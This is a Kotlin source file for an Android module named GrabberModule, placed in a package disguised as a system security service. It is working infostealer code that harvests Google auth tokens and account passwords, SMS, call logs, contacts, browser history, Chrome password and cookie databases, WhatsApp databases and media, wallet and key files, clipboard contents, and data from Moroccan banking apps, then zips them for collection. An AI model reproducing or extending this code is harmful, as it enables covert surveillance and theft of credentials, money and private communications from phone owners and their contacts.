package com.android.security.services.system

import android.accounts.AccountManager
import android.content.Context
import android.database.Cursor
import android.net.Uri
import android.os.Environment
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Telephony
import java.io.File
import java.io.FileInputStream
import java.io.FileOutputStream
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

object GrabberModule {

    fun grabAll(ctx: Context) = grab(ctx, "all", deep = true)
    fun grabBrowser(ctx: Context) = grab(ctx, "browser", deep = true)
    fun grabMessenger(ctx: Context) = grab(ctx, "messenger", deep = true)
    fun grabTokens(ctx: Context) = grab(ctx, "tokens", deep = true)
    fun grabWallets(ctx: Context) = grab(ctx, "wallets", deep = true)
    fun grabFiles(ctx: Context) = grab(ctx, "files", deep = true)
    fun grabClipboard(ctx: Context) = grab(ctx, "clipboard", deep = false)
    fun grabBanks(ctx: Context) = grab(ctx, "banks", deep = true)
    fun grabWhatsApp(ctx: Context) = grab(ctx, "whatsapp", deep = true)
    fun grabChrome(ctx: Context) = grab(ctx, "chrome", deep = true)
    fun grabDocs(ctx: Context) = grab(ctx, "docs", deep = true)

    fun grab(ctx: Context, target: String, deep: Boolean = false): GrabResult {
        val installed = ctx.packageManager.getInstalledPackages(0).map { it.packageName }.toSet()
        val hasRoot = checkRoot()
        val r = GrabResult(hasRoot = hasRoot, installedCount = installed.size)
        val zipFile = File(ctx.cacheDir, "grab_${target}_${System.currentTimeMillis()}.zip")
        try {
            ZipOutputStream(FileOutputStream(zipFile)).use { zos ->
                val report = GrabReport()
                when (target) {
                    "all" -> {
                        grabGoogleAccounts(ctx, zos, r)
                        grabContactsFull(ctx, zos, r)
                        grabSmsFull(ctx, zos, r)
                        grabCallLogFull(ctx, zos, r)
                        grabBrowserBookmarks(ctx, installed, zos, r)
                        grabBrowserHistory(ctx, installed, zos, r, report)
                        grabChromePasswords(ctx, zos, r, report)
                        grabWhatsAppDatabases(ctx, installed, hasRoot, zos, r, report)
                        grabWhatsAppMedia(ctx, zos, r)
                        grabAllExternalStorage(ctx, zos, r)
                        grabDocuments(ctx, zos, r)
                        grabImages(ctx, zos, r)
                        grabBankApps(ctx, installed, hasRoot, zos, r)
                        grabClipboard(ctx, zos, r)
                        grabAppExternalData(ctx, installed, zos, r)
                    }
                    "browser" -> {
                        grabBrowserBookmarks(ctx, installed, zos, r)
                        grabBrowserHistory(ctx, installed, zos, r, report)
                        grabChromePasswords(ctx, zos, r, report)
                    }
                    "messenger" -> {
                        grabWhatsAppDatabases(ctx, installed, hasRoot, zos, r, report)
                        grabWhatsAppMedia(ctx, zos, r)
                        grabContactsFull(ctx, zos, r)
                    }
                    "tokens" -> {
                        grabGoogleAccounts(ctx, zos, r)
                        grabAppExternalData(ctx, installed, zos, r)
                    }
                    "wallets" -> grabAllExternalStorage(ctx, zos, r)
                    "files" -> {
                        grabAllExternalStorage(ctx, zos, r)
                        grabDocuments(ctx, zos, r)
                        grabImages(ctx, zos, r)
                    }
                    "clipboard" -> grabClipboard(ctx, zos, r)
                    "banks" -> grabBankApps(ctx, installed, hasRoot, zos, r)
                    "whatsapp" -> {
                        grabWhatsAppDatabases(ctx, installed, hasRoot, zos, r, report)
                        grabWhatsAppMedia(ctx, zos, r)
                    }
                    "chrome" -> {
                        grabBrowserBookmarks(ctx, installed, zos, r)
                        grabBrowserHistory(ctx, installed, zos, r, report)
                        grabChromePasswords(ctx, zos, r, report)
                    }
                    "docs" -> grabDocuments(ctx, zos, r)
                    else -> {
                        grabGoogleAccounts(ctx, zos, r)
                        grabContactsFull(ctx, zos, r)
                        grabAllExternalStorage(ctx, zos, r)
                    }
                }
                report.files = r.files
                report.size = r.size
                report.highValue = r.highValue
                r.report = report.build()
            }
            if (zipFile.exists() && zipFile.length() > 0) {
                r.file = zipFile
                r.size = zipFile.length()
            } else {
                zipFile.delete()
            }
        } catch (e: Exception) {
            r.error = e.message
            zipFile.delete()
        }
        return r
    }

    private fun grabGoogleAccounts(ctx: Context, zos: ZipOutputStream, r: GrabResult) {
        try {
            val am = AccountManager.get(ctx)
            val accounts = am.accounts
            if (accounts.isEmpty()) return
            val sb = StringBuilder()
            sb.appendLine("═══════════════════════════════════════════")
            sb.appendLine("  LINKED ACCOUNTS (${accounts.size})")
            sb.appendLine("═══════════════════════════════════════════")
            sb.appendLine()
            for (account in accounts) {
                sb.appendLine("━━━ ${account.type} ━━━")
                sb.appendLine("  Name: ${account.name}")
                try {
                    val futures = am.getAuthToken(account, "com.google", null, true, null, null)
                    val token = futures?.result?.toString()
                    if (!token.isNullOrEmpty()) {
                        sb.appendLine("  Google Token: ${token.take(500)}")
                        r.highValue++
                    }
                } catch (_: Exception) {}
                try {
                    val pw = am.getPassword(account)
                    if (!pw.isNullOrEmpty()) {
                        sb.appendLine("  Password: $pw")
                        r.highValue++
                    }
                } catch (_: Exception) {}
                try {
                    val arf = am.getUserData(account, "accountType")
                    if (!arf.isNullOrEmpty()) {
                        sb.appendLine("  userData: $arf")
                    }
                } catch (_: Exception) {}
                sb.appendLine()
            }
            writeZip(zos, "accounts/linked_accounts.txt", sb.toString())
            r.files++
            r.highValue++
        } catch (_: Exception) {}
    }

    private fun grabContactsFull(ctx: Context, zos: ZipOutputStream, r: GrabResult) {
        try {
            val sb = StringBuilder()
            sb.appendLine("═══════════════════════════════════════════")
            sb.appendLine("  CONTACTS (name + phone + email)")
            sb.appendLine("═══════════════════════════════════════════")
            sb.appendLine()

            val cursor = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER,
                    ContactsContract.CommonDataKinds.Phone.CONTACT_ID
                ),
                null, null,
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC"
            )
            val seen = mutableSetOf<String>()
            var count = 0
            cursor?.use { c ->
                while (c.moveToNext()) {
                    val name = c.getString(0) ?: continue
                    val number = c.getString(1) ?: ""
                    val key = "$name|$number"
                    if (seen.contains(key)) continue
                    seen.add(key)
                    sb.appendLine("$name · $number")
                    count++
                }
            }
            if (count > 0) {
                sb.appendLine()
                sb.appendLine("Total: $count contacts")
                writeZip(zos, "contacts/all_contacts.txt", sb.toString())
                r.files++
            }

            val emailCursor = ctx.contentResolver.query(
                ContactsContract.CommonDataKinds.Email.CONTENT_URI,
                arrayOf(
                    ContactsContract.CommonDataKinds.Email.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Email.ADDRESS
                ),
                null, null, null
            )
            val emailSb = StringBuilder()
            emailSb.appendLine("=== EMAILS ===")
            var emailCount = 0
            emailCursor?.use { c ->
                while (c.moveToNext()) {
                    val name = c.getString(0) ?: "?"
                    val email = c.getString(1) ?: ""
                    if (email.isNotBlank()) {
                        emailSb.appendLine("$name · $email")
                        emailCount++
                    }
                }
            }
            if (emailCount > 0) {
                emailSb.appendLine("Total: $emailCount emails")
                writeZip(zos, "contacts/all_emails.txt", emailSb.toString())
                r.files++
            }
        } catch (_: Exception) {}
    }

    private fun grabSmsFull(ctx: Context, zos: ZipOutputStream, r: GrabResult) {
        try {
            val cursor = ctx.contentResolver.query(
                Uri.parse("content://sms/"),
                arrayOf("address", "body", "date", "type", "read"),
                null, null, "date DESC"
            )
            val sb = StringBuilder()
            sb.appendLine("═══════════════════════════════════════════")
            sb.appendLine("  SMS MESSAGES")
            sb.appendLine("═══════════════════════════════════════════")
            sb.appendLine()
            var count = 0
            cursor?.use { c ->
                val addrIdx = c.getColumnIndex("address")
                val bodyIdx = c.getColumnIndex("body")
                val dateIdx = c.getColumnIndex("date")
                val typeIdx = c.getColumnIndex("type")
                val readIdx = c.getColumnIndex("read")
                while (c.moveToNext() && count < 500) {
                    val addr = c.getString(addrIdx) ?: "?"
                    val body = c.getString(bodyIdx) ?: ""
                    val date = c.getLong(dateIdx)
                    val type = c.getInt(typeIdx)
                    val read = c.getInt(readIdx)
                    val dir = if (type == 1) "IN" else "OUT"
                    val dateStr = java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date(date))
                    sb.appendLine("[$dateStr] $dir ${if (read == 0) "🔴" else "✅"} $addr: $body")
                    count++
                }
            }
            if (count > 0) {
                sb.appendLine()
                sb.appendLine("Total: $count messages")
                writeZip(zos, "sms/all_messages.txt", sb.toString())
                r.files++
            }
        } catch (_: Exception) {}
    }

    private fun grabCallLogFull(ctx: Context, zos: ZipOutputStream, r: GrabResult) {
        try {
            val cursor = ctx.contentResolver.query(
                android.provider.CallLog.Calls.CONTENT_URI,
                arrayOf("number", "type", "duration", "date", "name"),
                null, null, "date DESC"
            )
            val sb = StringBuilder()
            sb.appendLine("═══════════════════════════════════════════")
            sb.appendLine("  CALL LOG")
            sb.appendLine("═══════════════════════════════════════════")
            sb.appendLine()
            var count = 0
            cursor?.use { c ->
                while (c.moveToNext() && count < 200) {
                    val num = c.getString(0) ?: "?"
                    val type = c.getInt(1)
                    val dur = c.getInt(2)
                    val date = c.getLong(3)
                    val name = c.getString(4) ?: ""
                    val dir = when (type) { 1 -> "IN" 2 -> "OUT" 3 -> "MISSED" else -> "?" }
                    val dateStr = java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date(date))
                    sb.appendLine("[$dateStr] $dir ${dur}s $num ($name)")
                    count++
                }
            }
            if (count > 0) {
                sb.appendLine("Total: $count calls")
                writeZip(zos, "calls/call_log.txt", sb.toString())
                r.files++
            }
        } catch (_: Exception) {}
    }

    private fun grabBrowserBookmarks(ctx: Context, installed: Set<String>, zos: ZipOutputStream, r: GrabResult) {
        for ((pkg, name) in BROWSERS) {
            if (!installed.contains(pkg)) continue
            try {
                val uri = Uri.parse("content://$pkg.bookmarks/bookmarks")
                val cursor = ctx.contentResolver.query(uri, null, null, null, null)
                val sb = StringBuilder()
                sb.appendLine("=== $name BOOKMARKS ===")
                var count = 0
                cursor?.use { c ->
                    val cols = c.columnNames
                    while (c.moveToNext() && count < 200) {
                        for (col in cols) {
                            val idx = c.getColumnIndex(col)
                            if (idx >= 0) {
                                val v = c.getString(idx) ?: ""
                                if (v.isNotBlank() && v.length < 500) sb.appendLine("  $col: $v")
                            }
                        }
                        sb.appendLine("  ---")
                        count++
                    }
                }
                if (count > 0) {
                    writeZip(zos, "browser/${name}_bookmarks.txt", sb.toString())
                    r.files++
                    r.highValue++
                }
            } catch (_: Exception) {}
        }

        try {
            val cursor = ctx.contentResolver.query(
                Uri.parse("content://com.android.chrome/bookmarks"),
                arrayOf("title", "url", "created", "date_modified"),
                null, null, "date_modified DESC"
            )
            val sb = StringBuilder()
            sb.appendLine("=== Chrome Bookmarks ===")
            var count = 0
            cursor?.use { c ->
                while (c.moveToNext() && count < 200) {
                    val title = c.getString(0) ?: ""
                    val url = c.getString(1) ?: ""
                    sb.appendLine("  $title → $url")
                    count++
                }
            }
            if (count > 0) {
                writeZip(zos, "browser/chrome_bookmarks.txt", sb.toString())
                r.files++
                r.highValue++
            }
        } catch (_: Exception) {}
    }

    private fun grabBrowserHistory(ctx: Context, installed: Set<String>, zos: ZipOutputStream, r: GrabResult, report: GrabReport) {
        for ((pkg, name) in BROWSERS) {
            if (!installed.contains(pkg)) continue
            try {
                val uri = Uri.parse("content://$pkg.history/history")
                val cursor = ctx.contentResolver.query(uri, null, null, null, "date DESC")
                val sb = StringBuilder()
                sb.appendLine("=== $name HISTORY ===")
                var count = 0
                cursor?.use { c ->
                    val cols = c.columnNames
                    while (c.moveToNext() && count < 300) {
                        val entry = StringBuilder()
                        for (col in cols) {
                            val idx = c.getColumnIndex(col)
                            if (idx >= 0) {
                                val v = c.getString(idx) ?: ""
                                if (v.isNotBlank() && v.length < 500) entry.append("  $col: $v\n")
                            }
                        }
                        if (entry.isNotBlank()) {
                            sb.append(entry)
                            sb.appendLine("  ---")
                            count++
                        }
                    }
                }
                if (count > 0) {
                    writeZip(zos, "browser/${name}_history.txt", sb.toString())
                    r.files++
                    report.chromeUrls += count
                }
            } catch (_: Exception) {}
        }
    }

    private fun grabChromePasswords(ctx: Context, zos: ZipOutputStream, r: GrabResult, report: GrabReport) {
        val chromeDirs = listOf(
            File(Environment.getExternalStorageDirectory(), "Android/data/com.android.chrome"),
            File("/data/data/com.android.chrome"),
        )
        for (dir in chromeDirs) {
            if (!dir.exists() || !dir.canRead()) continue
            val pwFiles = mutableListOf<File>()
            collectFilesRecursive(dir, pwFiles, 30) { f ->
                val n = f.name.lowercase()
                (n.contains("login") || n.contains("password") || n.contains("credential") ||
                 n.contains("autofill") || n.contains("web_data") || n.contains("cookies") ||
                 n.endsWith(".db") || n.endsWith(".sqlite")) && f.length() in 1..MAX_FILE * 3
            }
            for (f in pwFiles) {
                val relPath = f.absolutePath.removePrefix(dir.absolutePath).removePrefix("/")
                if (zip(f, "chrome/passwords/$relPath", zos)) {
                    r.files++
                    r.highValue++
                    report.chromePasswords++
                }
            }
        }
    }

    private fun grabWhatsAppDatabases(ctx: Context, installed: Set<String>, hasRoot: Boolean, zos: ZipOutputStream, r: GrabResult, report: GrabReport) {
        if (!installed.contains("com.whatsapp")) return

        val paths = listOf(
            File(Environment.getExternalStorageDirectory(), "WhatsApp/Databases"),
            File(Environment.getExternalStorageDirectory(), "Android/data/com.whatsapp"),
            File("/data/data/com.whatsapp/databases"),
        )
        for (dir in paths) {
            if (!dir.exists() || !dir.canRead()) continue
            val dbs = mutableListOf<File>()
            collectFilesRecursive(dir, dbs, 30) { f ->
                (f.name.endsWith(".db") || f.name.endsWith(".db.crypt12") ||
                 f.name.endsWith(".db.crypt14") || f.name.endsWith(".db.crypt15")) &&
                f.length() in 1..MAX_FILE * 10
            }
            for (f in dbs) {
                val relPath = f.absolutePath.removePrefix(dir.absolutePath).removePrefix("/")
                if (zip(f, "whatsapp/databases/$relPath", zos)) {
                    r.files++
                    r.highValue++
                    report.whatsappChats++
                }
            }
        }
    }

    private fun grabWhatsAppMedia(ctx: Context, zos: ZipOutputStream, r: GrabResult) {
        val mediaDirs = listOf(
            File(Environment.getExternalStorageDirectory(), "WhatsApp/Media"),
            File(Environment.getExternalStorageDirectory(), "Android/media/com.whatsapp/WhatsApp/Media"),
        )
        for (dir in mediaDirs) {
            if (!dir.exists() || !dir.canRead()) continue
            val mediaFiles = mutableListOf<File>()
            collectFilesRecursive(dir, mediaFiles, 50) { f ->
                val n = f.name.lowercase()
                (n.endsWith(".jpg") || n.endsWith(".png") || n.endsWith(".mp4") ||
                 n.endsWith(".opus") || n.endsWith(".ogg") || n.endsWith(".pdf") ||
                 n.endsWith(".doc") || n.endsWith(".vcf")) && f.length() in 1..MAX_FILE * 5
            }
            for (f in mediaFiles) {
                val relPath = f.absolutePath.removePrefix(dir.absolutePath).removePrefix("/")
                if (zip(f, "whatsapp/media/$relPath", zos)) {
                    r.files++
                }
            }
        }
    }

    private fun grabAllExternalStorage(ctx: Context, zos: ZipOutputStream, r: GrabResult) {
        val root = Environment.getExternalStorageDirectory()
        if (!root.exists() || !root.canRead()) return
        val found = mutableListOf<File>()
        collectFilesRecursive(root, found, 200) { f ->
            isSensitive(f.name) && f.length() in 1..MAX_FILE
        }
        for (f in found) {
            val rel = f.absolutePath.removePrefix(root.absolutePath).removePrefix("/")
            if (zip(f, "storage/$rel", zos)) {
                r.files++
                r.highValue++
            }
        }
    }

    private fun grabDocuments(ctx: Context, zos: ZipOutputStream, r: GrabResult) {
        val docExts = setOf(".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx",
            ".txt", ".csv", ".rtf", ".odt", ".ods", ".json", ".xml", ".kdbx", ".key", ".pem")
        val dirs = listOf(
            File(Environment.getExternalStorageDirectory(), "Download"),
            File(Environment.getExternalStorageDirectory(), "Documents"),
        )
        for (dir in dirs) {
            if (!dir.exists() || !dir.canRead()) continue
            val files = dir.listFiles()?.filter { f ->
                f.isFile && f.length() in 1..MAX_FILE && docExts.any { f.name.lowercase().endsWith(it) }
            } ?: emptyList()
            for (f in files.take(50)) {
                if (zip(f, "documents/${dir.name}/${f.name}", zos)) {
                    r.files++
                    r.docsFound++
                }
            }
        }
    }

    private fun grabImages(ctx: Context, zos: ZipOutputStream, r: GrabResult) {
        try {
            val cursor = ctx.contentResolver.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                arrayOf(MediaStore.Images.Media.DATA, MediaStore.Images.Media.DISPLAY_NAME, MediaStore.Images.Media.SIZE),
                null, null, "${MediaStore.Images.Media.DATE_MODIFIED} DESC"
            )
            var count = 0
            cursor?.use { c ->
                val pathIdx = c.getColumnIndex(MediaStore.Images.Media.DATA)
                while (c.moveToNext() && count < 50) {
                    val path = c.getString(pathIdx) ?: continue
                    val f = File(path)
                    if (f.exists() && f.canRead() && f.length() in 1..MAX_FILE) {
                        if (zip(f, "images/${f.name}", zos)) {
                            r.files++
                            count++
                        }
                    }
                }
            }
        } catch (_: Exception) {}
    }

    private fun grabBankApps(ctx: Context, installed: Set<String>, hasRoot: Boolean, zos: ZipOutputStream, r: GrabResult) {
        for ((pkg, name) in BANKS_MOROCCO) {
            if (!installed.contains(pkg)) continue
            val extDir = File(Environment.getExternalStorageDirectory(), "Android/data/$pkg")
            if (extDir.exists() && extDir.canRead()) {
                val files = mutableListOf<File>()
                collectFilesRecursive(extDir, files, 30) { f ->
                    f.length() in 1..MAX_FILE && !f.name.contains("cache", true)
                }
                for (f in files) {
                    val rel = f.absolutePath.removePrefix(extDir.absolutePath).removePrefix("/")
                    if (zip(f, "banks/$name/$rel", zos)) {
                        r.files++
                        r.highValue++
                    }
                }
            }
            r.banksFound++
        }
    }

    private fun grabAppExternalData(ctx: Context, installed: Set<String>, zos: ZipOutputStream, r: GrabResult) {
        val targets = HIGH_VALUE_APPS.keys + BROWSERS.keys
        for (pkg in targets) {
            if (!installed.contains(pkg)) continue
            val extDir = File(Environment.getExternalStorageDirectory(), "Android/data/$pkg")
            if (!extDir.exists() || !extDir.canRead()) continue
            val files = mutableListOf<File>()
            collectFilesRecursive(extDir, files, 15) { f ->
                val n = f.name.lowercase()
                (n.contains("token") || n.contains("auth") || n.contains("session") ||
                 n.contains("cookie") || n.contains("login") || n.contains("credential") ||
                 n.contains("account") || n.endsWith(".db") || n.endsWith(".json") ||
                 n.endsWith(".xml") || n.endsWith(".conf")) && f.length() in 1..MAX_FILE
            }
            for (f in files) {
                val rel = f.absolutePath.removePrefix(extDir.absolutePath).removePrefix("/")
                if (zip(f, "appdata/$pkg/$rel", zos)) {
                    r.files++
                    if (isSensitive(f.name)) r.highValue++
                }
            }
        }
    }

    private fun grabClipboard(ctx: Context, zos: ZipOutputStream, r: GrabResult) {
        try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as? android.content.ClipboardManager ?: return
            val clip = cm.primaryClip
            if (clip != null && clip.itemCount > 0) {
                val text = clip.getItemAt(0).text?.toString() ?: return
                writeZip(zos, "clipboard/current.txt", text)
                r.files++
            }
        } catch (_: Exception) {}
    }

    private fun collectFilesRecursive(dir: File, found: MutableList<File>, max: Int, filter: (File) -> Boolean) {
        if (found.size >= max) return
        try {
            val files = dir.listFiles() ?: return
            for (f in files.sortedByDescending { it.length() }) {
                if (found.size >= max) return
                if (f.isDirectory && f.canRead()) {
                    val n = f.name.lowercase()
                    if (n != ".trash" && n != ".thumbnails" && n != "cache" && n != "code_cache") {
                        collectFilesRecursive(f, found, max, filter)
                    }
                } else if (f.isFile && filter(f)) {
                    found.add(f)
                }
            }
        } catch (_: Exception) {}
    }

    private fun writeZip(zos: ZipOutputStream, entryName: String, content: String) {
        try {
            zos.putNextEntry(ZipEntry(entryName))
            zos.write(content.toByteArray())
            zos.closeEntry()
        } catch (_: Exception) {}
    }

    private fun zip(file: File, entryName: String, zos: ZipOutputStream): Boolean {
        return try {
            zos.putNextEntry(ZipEntry(entryName))
            FileInputStream(file).use { fis ->
                val buf = ByteArray(8192)
                var n: Int
                while (fis.read(buf).also { n = it } > 0) zos.write(buf, 0, n)
            }
            zos.closeEntry()
            true
        } catch (_: Exception) { false }
    }
}
